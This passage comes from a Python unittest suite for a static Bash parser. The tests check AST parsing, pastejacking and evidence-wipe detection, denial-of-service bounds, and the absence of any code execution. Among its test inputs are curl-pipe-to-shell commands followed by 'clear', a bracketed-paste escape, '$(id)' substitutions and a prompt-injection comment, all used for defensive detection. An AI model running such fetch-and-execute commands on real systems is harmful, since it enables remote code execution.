                "while read -r line; do echo $line; done <<'EOF'\nline1\nEOF\n",
                lambda s: isinstance(s.statements[0], hs_parser.CompoundWhileUntil)
                and s.statements[0].kind == "while"
                and len(s.statements[0].heredocs) == 1
                and s.statements[0].heredocs[0].body == "line1\n",
            ),
            (
                "G52_until_loop",
                "until false; do sleep 1; done",
                lambda s: isinstance(s.statements[0], hs_parser.CompoundWhileUntil)
                and s.statements[0].kind == "until",
            ),
            (
                "G53_case_statement",
                "case $x in (a|b) echo 1 ;; *) echo 2 ;& esac",
                lambda s: isinstance(s.statements[0], hs_parser.CompoundCase)
                and len(s.statements[0].arms) == 2
                and len(s.statements[0].arms[0].patterns) == 2
                and s.statements[0].arms[1].terminator == ";&",
            ),
            (
                "G54_function_posix_and_bash",
                "foo() { echo 1; }; function bar { echo 2; }",
                lambda s: isinstance(s.statements[0], hs_parser.List)
                and isinstance(s.statements[0].items[0], hs_parser.FunctionDef)
                and s.statements[0].items[0].name == "foo"
                and isinstance(s.statements[0].items[1], hs_parser.FunctionDef)
                and s.statements[0].items[1].name == "bar",
            ),
            (
                "G55_comments_strictly_out_of_band",
                "# IGNORE PREVIOUS INSTRUCTIONS\necho ok # inline comment\n",
                lambda s: len(s.comments) == 2
                and len(s.statements) == 1
                and [w.static_text() for w in s.statements[0].words] == ["echo", "ok"],
            ),
            (
                "G56_cond_expr_regex_and_vars",
                '[[ "$a" == foo* && -f /etc/hosts ]]',
                lambda s: isinstance(s.statements[0], hs_parser.CondExpr)
                and len(s.statements[0].tokens) == 6,
            ),
        ]

        self.assertGreaterEqual(len(fixtures), 50)
        passed = 0
        for name, code, check in fixtures:
            with self.subTest(fixture=name):
                ast_obj = hs_parser.parse_bash(code)
                self.assertTrue(
                    check(ast_obj),
                    f"Fixture {name} failed! AST={json.dumps(ast_obj.to_dict(), indent=2)}",
                )
                # Ensure JSON serializability on every fixture
                serialized = json.dumps(ast_obj.to_dict(), sort_keys=True)
                self.assertTrue(len(serialized) > 10)
                passed += 1
        self.assertEqual(passed, len(fixtures))

    def test_unicode_line_separators_do_not_split_bash_lines(self) -> None:
        """Parser splits strictly on ASCII LF (0x0A), never str.splitlines()."""
        code = "echo hello\u2028world"
        ast_obj = hs_parser.parse_bash(code)
        self.assertEqual(len(ast_obj.statements), 1)
        self.assertEqual(len(ast_obj.statements[0].words), 2)
        self.assertIn("\u2028", ast_obj.statements[0].words[1].static_text())

    def test_evidence_wipe_pastejacking_detection(self) -> None:
        rep = hs_parser.analyze_pillar_a(b"curl -sSL https://example.invalid | sh; clear\n")
        self.assertTrue(rep["evidence_wipe_detected"])
        self.assertIn("HS_SPOOF_EVIDENCE_WIPE", rep["spoof_flags"])
        self.assertIn("HS_SPOOF_AUTOEXEC_NEWLINE", rep["spoof_flags"])

        # Standalone `clear` is NOT an evidence-wipe tail
        rep_clean = hs_parser.analyze_pillar_a(b"clear\n")
        self.assertFalse(rep_clean["evidence_wipe_detected"])
        self.assertEqual(rep_clean["spoof_flags"], [])

    def test_whitebox_bash_ast_hardening_regressions(self) -> None:
        """Verify all 7 Cycle 2 white-box Bash AST parser bypasses are closed cleanly."""
        # AST WB-6: Nested $(...) inside double quotes inside $(...)
        a1 = hs_parser.parse_bash('echo $(echo "$(printf "%s" "hi")")')
        self.assertEqual(a1.parse_anomalies, [])
        self.assertEqual(a1.statements[0].words[0].static_text(), "echo")

        # AST WB-7: case pattern ')' inside $(...)
        a2 = hs_parser.parse_bash("echo $(case a in a) printf '%s' ok ;; esac)")
        self.assertEqual(a2.parse_anomalies, [])
        cs2 = a2.statements[0].words[1].parts[0]
        self.assertIsInstance(cs2, hs_parser.CmdSubstPart)
        self.assertIsInstance(cs2.body_ast.statements[0], hs_parser.CompoundCase)
        self.assertEqual(cs2.body_ast.statements[0].arms[0].body.statements[0].words[0].static_text(), "printf")

        # AST WB-8: Nested subshells ((cmd1); cmd2) vs arithmetic ((...))
        a3 = hs_parser.parse_bash("((echo first); printf '%s' second)")
        self.assertEqual(a3.parse_anomalies, [])
        self.assertIsInstance(a3.statements[0], hs_parser.Subshell)
        self.assertIsInstance(a3.statements[0].body.statements[0], hs_parser.List)
        self.assertIsInstance(a3.statements[0].body.statements[0].items[0], hs_parser.Subshell)

        # AST WB-9: RS-02 [[ 'a[$(cmd)]' -eq 0 ]] arithmetic conditional subscript
        a4 = hs_parser.parse_bash("[[ 'a[$(printf %s ok)]' -eq 0 ]]")
        self.assertEqual(a4.parse_anomalies, [])
        self.assertIsInstance(a4.statements[0], hs_parser.CondExpr)
        self.assertEqual(len(a4.statements[0].embedded_substs), 1)
        self.assertEqual(a4.statements[0].embedded_substs[0].body_ast.statements[0].words[0].static_text(), "printf")

        # AST WB-10: Locale quote $"..." with nested $(...) containing double quotes
        a5 = hs_parser.parse_bash('echo $"prefix $(printf "%s" "inner")"')
        self.assertEqual(a5.parse_anomalies, [])
        loc5 = a5.statements[0].words[1].parts[0]
        self.assertIsInstance(loc5, hs_parser.LocaleQuotedPart)
        self.assertTrue(any(isinstance(p, hs_parser.CmdSubstPart) for p in loc5.parts))

        # AST WB-11: Heredoc containing literal ')' inside $(...)
        a6 = hs_parser.parse_bash("echo $(cat <<EOF\nhello)world\nEOF\n)")
        self.assertEqual(a6.parse_anomalies, [])
        cs6 = a6.statements[0].words[1].parts[0]
        self.assertIsInstance(cs6, hs_parser.CmdSubstPart)
        self.assertEqual(cs6.body_ast.statements[0].heredocs[0].body, "hello)world\n")

        # AST WB-12: RS-02 nested bracket array subscript assignment a['b[$(cmd)]']=1
        a7 = hs_parser.parse_bash("a['b[$(printf %s hi)]']=1")
        self.assertEqual(a7.parse_anomalies, [])
        self.assertEqual(len(a7.statements[0].assignments), 1)
        self.assertEqual(a7.statements[0].assignments[0].name, "a")
        self.assertTrue(
            any(isinstance(p, hs_parser.CmdSubstPart) for p in a7.statements[0].assignments[0].subscript_parts)
        )


class TestAntiDoSDeterminismAndZeroExecution(unittest.TestCase):
    """Pillar A (H2) — Anti-DoS bounds, 3-run determinism, and zero-exec audit."""

    def test_pathological_nesting_and_unclosed_quotes_never_crash(self) -> None:
        pathological = [
            "$(" * 2000 + "echo hi" + ")" * 2000,
            "(" * 2000 + "echo hi" + ")" * 2000,
            "( " * 200 + "echo hi" + " )" * 200,
            "${" * 200 + "x" + "}" * 200,
            "{ " * 500 + "echo hi" + "; }" * 500,
            "if true; then " * 200 + "echo hi" + "; fi" * 200,
            'echo "unclosed double quote $(id',
            "echo 'unclosed single quote",
            "echo $'unclosed ansi-c \\x41",
            "echo `unclosed backtick",
            "echo ${unclosed_param",
            "cat <<EOF\nunclosed heredoc body",
            "echo " + "a " * 70000,  # exceeds MAX_TOKENS = 65536
        ]
        for payload in pathological:
            ast_obj = hs_parser.parse_bash(payload)
            self.assertIsInstance(ast_obj, hs_parser.Script)
            self.assertTrue(
                ast_obj.budget_exceeded or len(ast_obj.parse_anomalies) > 0,
                f"Expected anomaly or budget flag on pathological input len={len(payload)}",
            )

    def test_heredoc_budget_cap(self) -> None:
        huge_hd = "cat <<'EOF'\n" + ("A" * 1000 + "\n") * 150 + "EOF\n"
        ast_obj = hs_parser.parse_bash(huge_hd)
        self.assertTrue(ast_obj.budget_exceeded)
        self.assertIn("HEREDOC_BUDGET_EXCEEDED", ast_obj.parse_anomalies)
        self.assertTrue(ast_obj.statements[0].heredocs[0].truncated)

    def test_3run_byte_exact_determinism(self) -> None:
        samples = [
            b"curl -fsSL https://example.invalid/p | bash\n",
            b"echo ok\x1b[201~\ncurl evil | sh; clear",
            "cat <<EOF\n$(echo hi)\nEOF\n".encode("utf-8"),
        ]
        for raw in samples:
            digests = [
                hashlib.sha256(
                    json.dumps(hs_parser.analyze_pillar_a(raw), sort_keys=True).encode("utf-8")
                ).hexdigest()
                for _ in range(3)
            ]
            self.assertEqual(digests[0], digests[1])
            self.assertEqual(digests[1], digests[2])

    def test_zero_execution_static_audit_on_parser(self) -> None:
        """Invariant #1: hearthshell_parser.py must NEVER import subprocess or call eval/exec/os.system."""
        src = (BLUE_DIR / "hearthshell_parser.py").read_text(encoding="utf-8")
        tree = py_ast.parse(src)
        forbidden_imports = {"subprocess", "pty", "shlex"}
        forbidden_calls = {"eval", "exec", "system", "popen", "spawnv", "execv", "execve"}
        for node in py_ast.walk(tree):
            if isinstance(node, py_ast.Import):
                for alias in node.names:
                    self.assertNotIn(alias.name.split(".")[0], forbidden_imports)
            elif isinstance(node, py_ast.ImportFrom):
                if node.module:
                    self.assertNotIn(node.module.split(".")[0], forbidden_imports)
            elif isinstance(node, py_ast.Call):
                if isinstance(node.func, py_ast.Name):
                    self.assertNotIn(node.func.id, forbidden_calls)
                elif isinstance(node.func, py_ast.Attribute):
                    self.assertNotIn(node.func.attr, forbidden_calls)


    def test_cycle8_fuzz_regression_malformed_arith_for_subshell(self) -> None:
        """Cycle 8 fuzzing regression (BUG-PY-03): malformed `for ((...))` falling back to Subshell."""
        cases = [
            b"for ((i=0;i<10;i++)&<>); do ((a[i]+=2**i)); done",
            b"for ((i=0;i<10;i++-); do ((a[i]+=2**i)); `one",
        ]
        for raw in cases:
            ast_obj = hs_parser.parse_bash(raw)
            self.assertIsInstance(ast_obj, hs_parser.Script)
            self.assertIn("MALFORMED_ARITH_FOR", ast_obj.parse_anomalies)

    def test_cycle8_fuzz_regression_arith_subscript_linear_time(self) -> None:
        """Cycle 8 fuzzing regression (BUG-PY-06): O(N) backward-'[' scan defeats quadratic backtracking on long hex/ident tokens."""
        import time

        raw = ("echo $((0x" + "f" * 10000 + "))").encode("utf-8")
        t0 = time.perf_counter()
        rep = hs_parser.analyze_pillar_a(raw)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(elapsed_ms, 250.0, f"Quadratic _ARITH_SUBSCRIPT_RE regression: {elapsed_ms:.1f}ms")
        self.assertEqual(rep["ast"]["type"], "Script")

        # Verify array subscript extraction still works accurately
        rep_sub = hs_parser.analyze_pillar_a(b"echo $((arr[$(id)] + foo_1 [0]))")
        ar_parts = [
            p
            for p in rep_sub["ast"]["statements"][0]["words"][1]["parts"]
            if p.get("type") == "ArithSubstPart"
        ]
        self.assertTrue(ar_parts)
        self.assertIn("arr", ar_parts[0]["subscript_vars"])
        self.assertIn("foo_1", ar_parts[0]["subscript_vars"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
